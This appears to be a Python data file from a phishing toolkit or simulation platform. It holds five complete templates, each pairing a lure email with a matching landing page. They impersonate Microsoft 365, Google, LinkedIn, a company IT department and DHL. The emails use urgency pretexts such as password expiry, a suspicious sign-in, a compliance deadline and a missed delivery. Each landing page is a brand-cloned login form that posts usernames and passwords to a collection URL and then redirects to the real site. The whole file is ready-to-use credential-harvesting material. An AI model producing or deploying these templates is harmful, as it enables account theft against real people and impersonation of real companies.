"""
Pre-built phishing templates library.
Each template includes a matching email template AND landing page.
"""

TEMPLATE_LIBRARY = [
    {
        "id": "microsoft_365",
        "name": "Microsoft 365 — Password Expiry",
        "category": "Password Reset",
        "email": {
            "name": "Microsoft 365 Password Expiry",
            "subject": "⚠️ Action Required: Your Microsoft 365 password expires today",
            "html_content": """<!DOCTYPE html>
<html>
<body style="margin:0; padding:0; background:#f4f4f4; font-family:'Segoe UI',Arial,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#f4f4f4; padding:32px 0;">
<tr><td align="center">
<table width="600" cellpadding="0" cellspacing="0" style="background:#ffffff; border-radius:4px; box-shadow:0 2px 8px rgba(0,0,0,0.08);">
<tr><td style="padding:32px 40px 24px;">
    <img src="https://img-prod-cms-rt-microsoft-com.akamaized.net/cms/api/am/imageFileData/RE1Mu3b?ver=5c31" width="108" alt="Microsoft" style="display:block; margin-bottom:24px;">
    <h2 style="color:#1b1b1b; font-size:21px; font-weight:600; margin:0 0 16px;">Your password is about to expire</h2>
    <p style="color:#505050; font-size:14px; line-height:1.6; margin:0 0 12px;">Hi {{first_name}},</p>
    <p style="color:#505050; font-size:14px; line-height:1.6; margin:0 0 20px;">
        Your Microsoft 365 password will expire in <strong>24 hours</strong>.
        After expiration, you will be unable to access your email, Teams, and OneDrive files.
        To avoid losing access, please verify your account immediately.
    </p>
    <a href="{{phishing_url}}" style="display:inline-block; background:#0078d4; color:#ffffff; font-size:14px; font-weight:600; text-decoration:none; padding:12px 32px; border-radius:4px; margin:8px 0 24px;">
        Verify Account Now
    </a>
    <p style="color:#a0a0a0; font-size:12px; line-height:1.5; margin:0; border-top:1px solid #e8e8e8; padding-top:16px;">
        If you didn't request this change, please ignore this email. Your password will remain active until expiry.<br>
        This is an automated notification from Microsoft 365 IT Administration.<br>
        &copy; 2026 Microsoft Corporation, One Microsoft Way, Redmond, WA 98052
    </p>
</td></tr>
</table>
</td></tr>
</table>
</body>
</html>""",
            "text_content": "Hi {{first_name}},\n\nYour Microsoft 365 password will expire in 24 hours. To avoid losing access, please verify your account: {{phishing_url}}\n\n© 2026 Microsoft Corporation"
        },
        "landing_page": {
            "name": "Microsoft 365 Login",
            "redirect_url": "https://login.microsoftonline.com",
            "html_content": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Sign in to your account</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',Tahoma,Geneva,Verdana,sans-serif;background:#f2f2f2;display:flex;align-items:center;justify-content:center;min-height:100vh}
.container{background:#fff;width:440px;padding:44px;box-shadow:0 2px 6px rgba(0,0,0,.2)}
.logo{font-size:22px;font-weight:600;color:#1a1a1a;margin-bottom:16px;display:flex;align-items:center;gap:8px}
h1{font-size:24px;font-weight:300;color:#1b1b1b;margin-bottom:24px}
.field{margin-bottom:16px}
input[type=text],input[type=password],input[type=email]{width:100%;padding:10px;border:none;border-bottom:1px solid #666;font-size:15px;font-family:inherit;outline:none;background:transparent}
input:focus{border-bottom:2px solid #0067b8}
.link{display:block;color:#0067b8;font-size:13px;text-decoration:none;margin:8px 0 16px}
.btn{background:#0067b8;color:#fff;border:none;padding:10px 40px;font-size:15px;cursor:pointer;font-family:inherit;float:right}
.btn:hover{background:#005da6}
.footer{clear:both;padding-top:24px;font-size:13px;color:#666}
.footer a{color:#0067b8;text-decoration:none}
</style>
</head>
<body>
<div class="container">
<div class="logo">
<svg width="24" height="24" viewBox="0 0 24 24"><rect width="11" height="11" fill="#f25022"/><rect x="13" width="11" height="11" fill="#7fba00"/><rect y="13" width="11" height="11" fill="#00a4ef"/><rect x="13" y="13" width="11" height="11" fill="#ffb900"/></svg>
Microsoft</div>
<h1>Sign in</h1>
<form action="{{submit_url}}" method="POST">
<div class="field"><input type="text" name="username" placeholder="Email, phone, or Skype" required autofocus></div>
<div class="field"><input type="password" name="password" placeholder="Password" required></div>
<a href="#" class="link">Forgot password?</a>
<a href="#" class="link">No account? Create one!</a>
<button type="submit" class="btn">Sign in</button>
</form>
<p class="footer"><a href="#">Terms of Use</a> &middot; <a href="#">Privacy &amp; Cookies</a></p>
</div>
</body>
</html>"""
        }
    },
    {
        "id": "google_security",
        "name": "Google — Security Alert",
        "category": "Security Alert",
        "email": {
            "name": "Google Security Alert",
            "subject": "🔒 Security alert: New sign-in on your Google Account",
            "html_content": """<!DOCTYPE html>
<html>
<body style="margin:0; padding:0; background:#f8f9fa; font-family:'Google Sans',Roboto,Arial,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#f8f9fa; padding:32px 0;">
<tr><td align="center">
<table width="560" cellpadding="0" cellspacing="0" style="background:#ffffff; border-radius:8px; border:1px solid #dadce0;">
<tr><td style="padding:32px 40px;">
    <img src="https://www.gstatic.com/images/branding/googlelogo/2x/googlelogo_color_74x24dp.png" width="74" alt="Google" style="display:block; margin-bottom:24px;">
    <div style="background:#fce8e6; border-radius:50%; width:48px; height:48px; display:flex; align-items:center; justify-content:center; margin-bottom:16px;">
        <span style="font-size:24px;">⚠️</span>
    </div>
    <h2 style="color:#202124; font-size:18px; font-weight:400; margin:0 0 16px;">New sign-in detected</h2>
    <p style="color:#5f6368; font-size:14px; line-height:1.6; margin:0 0 12px;">Hi {{first_name}},</p>
    <p style="color:#5f6368; font-size:14px; line-height:1.6; margin:0 0 8px;">
        Someone just signed in to your Google Account from a new <strong>Windows</strong> device.
        If this was you, you don't need to do anything. If not, we'll help you secure your account.
    </p>
    <table style="background:#f8f9fa; border-radius:8px; padding:16px; width:100%; margin:16px 0;">
    <tr><td style="padding:12px 16px;">
        <p style="color:#5f6368; font-size:13px; margin:0 0 4px;">📍 <strong>Location:</strong> Moscow, Russia</p>
        <p style="color:#5f6368; font-size:13px; margin:0 0 4px;">💻 <strong>Device:</strong> Windows PC — Chrome</p>
        <p style="color:#5f6368; font-size:13px; margin:0;">🕐 <strong>Time:</strong> Today at 3:42 AM</p>
    </td></tr>
    </table>
    <a href="{{phishing_url}}" style="display:inline-block; background:#1a73e8; color:#ffffff; font-size:14px; font-weight:500; text-decoration:none; padding:10px 24px; border-radius:4px; margin:8px 0 24px;">
        Check Activity
    </a>
    <p style="color:#9aa0a6; font-size:11px; line-height:1.5; margin:0; border-top:1px solid #dadce0; padding-top:16px;">
        You received this email to let you know about important changes to your Google Account and services.<br>
        &copy; 2026 Google LLC, 1600 Amphitheatre Parkway, Mountain View, CA 94043
    </p>
</td></tr>
</table>
</td></tr>
</table>
</body>
</html>""",
            "text_content": "Hi {{first_name}},\n\nSomeone signed in to your Google Account from a new Windows device in Moscow, Russia. If this wasn't you, check activity: {{phishing_url}}\n\n© 2026 Google LLC"
        },
        "landing_page": {
            "name": "Google Sign-In",
            "redirect_url": "https://myaccount.google.com",
            "html_content": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Sign in – Google Accounts</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Google Sans',Roboto,Arial,sans-serif;background:#f8f9fa;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;width:450px;border-radius:8px;border:1px solid #dadce0;padding:48px 40px 36px}
.logo{text-align:center;margin-bottom:16px}
.logo img{width:75px}
h1{text-align:center;font-size:24px;font-weight:400;color:#202124;margin-bottom:8px}
.sub{text-align:center;font-size:16px;color:#5f6368;margin-bottom:28px}
.field{margin-bottom:20px;position:relative}
.field input{width:100%;padding:14px 16px;border:1px solid #dadce0;border-radius:4px;font-size:16px;font-family:inherit;outline:none;color:#202124}
.field input:focus{border-color:#1a73e8;border-width:2px}
.field label{position:absolute;left:16px;top:-8px;background:#fff;padding:0 4px;font-size:12px;color:#5f6368}
.forgot{color:#1a73e8;font-size:14px;text-decoration:none;display:inline-block;margin-bottom:28px}
.actions{display:flex;justify-content:space-between;align-items:center}
.create{color:#1a73e8;font-size:14px;text-decoration:none;font-weight:500}
.btn{background:#1a73e8;color:#fff;border:none;padding:10px 24px;border-radius:4px;font-size:14px;font-weight:500;cursor:pointer;font-family:inherit}
.btn:hover{background:#1557b0;box-shadow:0 1px 3px rgba(0,0,0,.2)}
.footer{text-align:center;margin-top:28px;font-size:12px;color:#5f6368}
.footer select{border:none;color:#5f6368;font-size:12px;background:none;cursor:pointer}
</style>
</head>
<body>
<div class="card">
<div class="logo"><img src="https://www.gstatic.com/images/branding/googlelogo/2x/googlelogo_color_74x24dp.png" alt="Google"></div>
<h1>Sign in</h1>
<p class="sub">Use your Google Account</p>
<form action="{{submit_url}}" method="POST">
<div class="field"><label>Email or phone</label><input type="text" name="username" required autofocus></div>
<div class="field"><label>Password</label><input type="password" name="password" required></div>
<a href="#" class="forgot">Forgot password?</a>
<div class="actions">
<a href="#" class="create">Create account</a>
<button type="submit" class="btn">Next</button>
</div>
</form>
<div class="footer"><select><option>English (United States)</option></select> &middot; Help &middot; Privacy &middot; Terms</div>
</div>
</body>
</html>"""
        }
    },
    {
        "id": "linkedin_connection",
        "name": "LinkedIn — Connection Request",
        "category": "Social Media",
        "email": {
            "name": "LinkedIn Connection Request",
            "subject": "{{first_name}}, you have 3 new connection requests",
            "html_content": """<!DOCTYPE html>
<html>
<body style="margin:0; padding:0; background:#f3f2ef; font-family:-apple-system,system-ui,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#f3f2ef; padding:32px 0;">
<tr><td align="center">
<table width="560" cellpadding="0" cellspacing="0" style="background:#ffffff; border-radius:8px; box-shadow:0 0 0 1px rgba(0,0,0,.08);">
<tr><td style="background:#0a66c2; padding:20px 40px; border-radius:8px 8px 0 0;">
    <span style="color:#fff; font-size:22px; font-weight:700;">in</span>
</td></tr>
<tr><td style="padding:32px 40px;">
    <h2 style="color:#191919; font-size:18px; font-weight:600; margin:0 0 16px;">You have pending connection requests</h2>
    <p style="color:#666; font-size:14px; line-height:1.6; margin:0 0 12px;">Hi {{first_name}},</p>
    <p style="color:#666; font-size:14px; line-height:1.6; margin:0 0 20px;">
        You have <strong>3 new connection requests</strong> waiting for your response.
        These people want to connect with you on LinkedIn. Review and accept their requests to grow your professional network.
    </p>
    <table style="width:100%; margin:16px 0; border-collapse:collapse;">
    <tr><td style="padding:12px 0; border-bottom:1px solid #e8e8e8;">
        <strong style="color:#191919;">Sarah Chen</strong><br>
        <span style="color:#666; font-size:13px;">Senior Recruiter at Google</span>
    </td></tr>
    <tr><td style="padding:12px 0; border-bottom:1px solid #e8e8e8;">
        <strong style="color:#191919;">James Miller</strong><br>
        <span style="color:#666; font-size:13px;">CTO at TechVentures Inc.</span>
    </td></tr>
    <tr><td style="padding:12px 0;">
        <strong style="color:#191919;">Emily Rodriguez</strong><br>
        <span style="color:#666; font-size:13px;">Cybersecurity Manager at Deloitte</span>
    </td></tr>
    </table>
    <a href="{{phishing_url}}" style="display:inline-block; background:#0a66c2; color:#ffffff; font-size:14px; font-weight:600; text-decoration:none; padding:10px 24px; border-radius:24px; margin:16px 0 24px;">
        View Connection Requests
    </a>
    <p style="color:#b0b0b0; font-size:11px; line-height:1.5; margin:0; border-top:1px solid #e8e8e8; padding-top:16px;">
        This email was sent to {{email}}. <a href="#" style="color:#0a66c2; text-decoration:none;">Unsubscribe</a><br>
        &copy; 2026 LinkedIn Corporation, 1000 W Maude Ave, Sunnyvale, CA 94085
    </p>
</td></tr>
</table>
</td></tr>
</table>
</body>
</html>""",
            "text_content": "Hi {{first_name}},\n\nYou have 3 new connection requests on LinkedIn. View them here: {{phishing_url}}\n\n© 2026 LinkedIn Corporation"
        },
        "landing_page": {
            "name": "LinkedIn Sign In",
            "redirect_url": "https://www.linkedin.com/mynetwork/",
            "html_content": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>LinkedIn Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;background:#f3f2ef;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh}
.logo{font-size:32px;font-weight:700;color:#0a66c2;margin-bottom:24px}
.card{background:#fff;width:400px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.15);padding:32px}
h1{font-size:32px;font-weight:600;color:#191919;margin-bottom:8px}
.sub{font-size:14px;color:#666;margin-bottom:24px}
.field{margin-bottom:16px}
.field label{display:block;font-size:14px;color:#191919;margin-bottom:4px;font-weight:500}
.field input{width:100%;padding:10px 12px;border:1px solid #b0b0b0;border-radius:4px;font-size:16px;font-family:inherit;outline:none}
.field input:focus{border-color:#0a66c2;box-shadow:0 0 0 1px #0a66c2}
.forgot{color:#0a66c2;font-size:14px;text-decoration:none;font-weight:600;display:block;margin-bottom:16px}
.btn{width:100%;background:#0a66c2;color:#fff;border:none;padding:12px;border-radius:24px;font-size:16px;font-weight:600;cursor:pointer;font-family:inherit}
.btn:hover{background:#004182}
.divider{text-align:center;margin:20px 0;color:#666;font-size:14px;position:relative}
.divider::before,.divider::after{content:'';position:absolute;top:50%;width:42%;height:1px;background:#ccc}
.divider::before{left:0}
.divider::after{right:0}
.join{text-align:center;font-size:14px;color:#191919;margin-top:16px}
.join a{color:#0a66c2;font-weight:600;text-decoration:none}
</style>
</head>
<body>
<div class="logo">Linked<span style="background:#0a66c2;color:#fff;padding:1px 6px;border-radius:4px;">in</span></div>
<div class="card">
<h1>Sign in</h1>
<p class="sub">Stay updated on your professional world</p>
<form action="{{submit_url}}" method="POST">
<div class="field"><label>Email or phone</label><input type="text" name="username" required autofocus></div>
<div class="field"><label>Password</label><input type="password" name="password" required></div>
<a href="#" class="forgot">Forgot password?</a>
<button type="submit" class="btn">Sign in</button>
</form>
<div class="divider">or</div>
<p class="join">New to LinkedIn? <a href="#">Join now</a></p>
</div>
</body>
</html>"""
        }
    },
    {
        "id": "it_password",
        "name": "IT Department — Mandatory Password Change",
        "category": "Internal IT",
        "email": {
            "name": "IT Department Password Change",
            "subject": "🔐 [MANDATORY] Password change required — Compliance deadline today",
            "html_content": """<!DOCTYPE html>
<html>
<body style="margin:0; padding:0; background:#eef2f7; font-family:'Segoe UI',Arial,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#eef2f7; padding:32px 0;">
<tr><td align="center">
<table width="580" cellpadding="0" cellspacing="0" style="background:#ffffff; border-radius:8px; border:1px solid #dde3eb;">
<tr><td style="background:#1a365d; padding:20px 40px; border-radius:8px 8px 0 0;">
    <span style="color:#fff; font-size:16px; font-weight:600;">🏢 IT Department — Security Notice</span>
</td></tr>
<tr><td style="padding:32px 40px;">
    <div style="background:#fef3cd; border-left:4px solid #f0ad4e; padding:12px 16px; margin-bottom:20px; border-radius:0 4px 4px 0;">
        <strong style="color:#856404;">⚠️ URGENT: Compliance deadline is today</strong>
    </div>
    <p style="color:#44546a; font-size:14px; line-height:1.6; margin:0 0 12px;">Dear {{first_name}} {{last_name}},</p>
    <p style="color:#44546a; font-size:14px; line-height:1.6; margin:0 0 12px;">
        As part of our quarterly security compliance requirements, all employees must update their
        network password by <strong>end of business today</strong>.
    </p>
    <p style="color:#44546a; font-size:14px; line-height:1.6; margin:0 0 20px;">
        Failure to update your password will result in your account being <strong>temporarily locked</strong>
        until you contact the IT Help Desk during business hours.
    </p>
    <a href="{{phishing_url}}" style="display:inline-block; background:#2563eb; color:#ffffff; font-size:14px; font-weight:600; text-decoration:none; padding:12px 32px; border-radius:6px; margin:8px 0 24px;">
        Change Password Now
    </a>
    <p style="color:#44546a; font-size:14px; line-height:1.6; margin:0 0 8px;">
        If you have already changed your password in the last 24 hours, please disregard this message.
    </p>
    <p style="color:#a0a0a0; font-size:12px; line-height:1.5; margin:20px 0 0; border-top:1px solid #e8e8e8; padding-top:16px;">
        Best regards,<br>
        <strong>IT Security Team</strong><br>
        Help Desk: ext. 4357 | it-support@company.com<br>
        <em>This is an automated message — do not reply directly.</em>
    </p>
</td></tr>
</table>
</td></tr>
</table>
</body>
</html>""",
            "text_content": "Dear {{first_name}},\n\nAs part of our quarterly security compliance, all employees must update their network password by end of business today. Change your password here: {{phishing_url}}\n\nIT Security Team"
        },
        "landing_page": {
            "name": "Company Password Portal",
            "redirect_url": "",
            "html_content": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Password Management Portal</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',Arial,sans-serif;background:#1a365d;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;width:420px;border-radius:8px;box-shadow:0 8px 32px rgba(0,0,0,.3);overflow:hidden}
.header{background:#2563eb;color:#fff;padding:24px 32px;text-align:center}
.header h1{font-size:18px;font-weight:600;margin-bottom:4px}
.header p{font-size:13px;opacity:.8}
.body{padding:32px}
.notice{background:#fff7ed;border:1px solid #fed7aa;border-radius:6px;padding:12px 16px;margin-bottom:24px;font-size:13px;color:#c2410c}
.field{margin-bottom:16px}
.field label{display:block;font-size:13px;font-weight:600;color:#44546a;margin-bottom:6px}
.field input{width:100%;padding:10px 12px;border:1px solid #d1d5db;border-radius:6px;font-size:14px;font-family:inherit;outline:none}
.field input:focus{border-color:#2563eb;box-shadow:0 0 0 3px rgba(37,99,235,.15)}
.btn{width:100%;background:#2563eb;color:#fff;border:none;padding:12px;border-radius:6px;font-size:14px;font-weight:600;cursor:pointer;font-family:inherit;margin-top:8px}
.btn:hover{background:#1d4ed8}
.footer{text-align:center;padding:0 32px 24px;font-size:11px;color:#9ca3af}
</style>
</head>
<body>
<div class="card">
<div class="header">
<h1>🔐 Password Management Portal</h1>
<p>Quarterly Security Compliance</p>
</div>
<div class="body">
<div class="notice">⚠️ For verification, please enter your current credentials before setting a new password.</div>
<form action="{{submit_url}}" method="POST">
<div class="field"><label>Username / Email</label><input type="text" name="username" placeholder="Enter your email address" required autofocus></div>
<div class="field"><label>Current Password</label><input type="password" name="password" placeholder="Enter your current password" required></div>
<button type="submit" class="btn">Verify & Continue</button>
</form>
</div>
<div class="footer">IT Security Team &middot; Protected by enterprise SSL</div>
</div>
</body>
</html>"""
        }
    },
    {
        "id": "delivery_dhl",
        "name": "DHL — Package Delivery Notification",
        "category": "Delivery",
        "email": {
            "name": "DHL Delivery Notification",
            "subject": "📦 DHL: Your package delivery requires action",
            "html_content": """<!DOCTYPE html>
<html>
<body style="margin:0; padding:0; background:#f5f5f5; font-family:Arial,Helvetica,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#f5f5f5; padding:32px 0;">
<tr><td align="center">
<table width="580" cellpadding="0" cellspacing="0" style="background:#ffffff; border-radius:4px;">
<tr><td style="background:#ffcc00; padding:16px 40px;">
    <span style="color:#d40511; font-size:28px; font-weight:900; letter-spacing:2px;">DHL</span>
</td></tr>
<tr><td style="padding:32px 40px;">
    <h2 style="color:#333; font-size:20px; font-weight:700; margin:0 0 16px;">Delivery Attempt Unsuccessful</h2>
    <p style="color:#555; font-size:14px; line-height:1.6; margin:0 0 12px;">Dear {{first_name}},</p>
    <p style="color:#555; font-size:14px; line-height:1.6; margin:0 0 16px;">
        We attempted to deliver your package today but were unable to do so.
        Your package is being held at our local facility and will be returned to sender
        in <strong>48 hours</strong> if no action is taken.
    </p>
    <table style="background:#f9f9f9; width:100%; border-collapse:collapse; margin:16px 0; border:1px solid #eee;">
    <tr><td style="padding:10px 16px; border-bottom:1px solid #eee; font-size:13px; color:#555;">📦 <strong>Tracking #:</strong></td><td style="padding:10px 16px; border-bottom:1px solid #eee; font-size:13px; color:#333;">4821-5739-8847</td></tr>
    <tr><td style="padding:10px 16px; border-bottom:1px solid #eee; font-size:13px; color:#555;">📅 <strong>Attempted:</strong></td><td style="padding:10px 16px; border-bottom:1px solid #eee; font-size:13px; color:#333;">Today at 2:15 PM</td></tr>
    <tr><td style="padding:10px 16px; font-size:13px; color:#555;">📍 <strong>Status:</strong></td><td style="padding:10px 16px; font-size:13px; color:#d40511; font-weight:600;">Action Required</td></tr>
    </table>
    <a href="{{phishing_url}}" style="display:inline-block; background:#d40511; color:#ffffff; font-size:14px; font-weight:700; text-decoration:none; padding:12px 32px; border-radius:4px; margin:16px 0 24px;">
        Schedule Redelivery
    </a>
    <p style="color:#aaa; font-size:11px; line-height:1.5; margin:0; border-top:1px solid #eee; padding-top:16px;">
        This is an automated notification from DHL Express. &copy; 2026 DHL International GmbH.
    </p>
</td></tr>
</table>
</td></tr>
</table>
</body>
</html>""",
            "text_content": "Dear {{first_name}},\n\nWe attempted to deliver your package (Tracking: 4821-5739-8847) but were unable to. Schedule redelivery: {{phishing_url}}\n\n© 2026 DHL International GmbH"
        },
        "landing_page": {
            "name": "DHL Redelivery Portal",
            "redirect_url": "https://www.dhl.com",
            "html_content": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>DHL — Schedule Redelivery</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:Arial,Helvetica,sans-serif;background:#f5f5f5;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;width:460px;border-radius:4px;box-shadow:0 2px 12px rgba(0,0,0,.15);overflow:hidden}
.top{background:#ffcc00;padding:20px 32px;display:flex;align-items:center;justify-content:space-between}
.top .logo{color:#d40511;font-size:28px;font-weight:900;letter-spacing:2px}
.top .tag{font-size:12px;color:#333;font-weight:600}
.body{padding:32px}
.body h2{font-size:18px;color:#333;margin-bottom:8px}
.body .desc{font-size:13px;color:#777;margin-bottom:24px;line-height:1.5}
.field{margin-bottom:16px}
.field label{display:block;font-size:12px;font-weight:700;color:#555;margin-bottom:4px;text-transform:uppercase}
.field input{width:100%;padding:10px 12px;border:1px solid #ddd;border-radius:4px;font-size:14px;font-family:inherit;outline:none}
.field input:focus{border-color:#d40511}
.btn{width:100%;background:#d40511;color:#fff;border:none;padding:12px;border-radius:4px;font-size:14px;font-weight:700;cursor:pointer;margin-top:8px}
.btn:hover{background:#b8040e}
.footer{text-align:center;padding:16px 32px;font-size:11px;color:#aaa;border-top:1px solid #eee}
</style>
</head>
<body>
<div class="card">
<div class="top"><span class="logo">DHL</span><span class="tag">EXPRESS</span></div>
<div class="body">
<h2>Verify Your Identity</h2>
<p class="desc">For security purposes, please sign in to your DHL account to schedule a redelivery for tracking #4821-5739-8847.</p>
<form action="{{submit_url}}" method="POST">
<div class="field"><label>Email Address</label><input type="text" name="username" placeholder="your.email@example.com" required autofocus></div>
<div class="field"><label>Password</label><input type="password" name="password" placeholder="Enter your password" required></div>
<button type="submit" class="btn">Sign In & Schedule</button>
</form>
</div>
<div class="footer">&copy; 2026 DHL International GmbH. All rights reserved.</div>
</div>
</body>
</html>"""
        }
    }
]
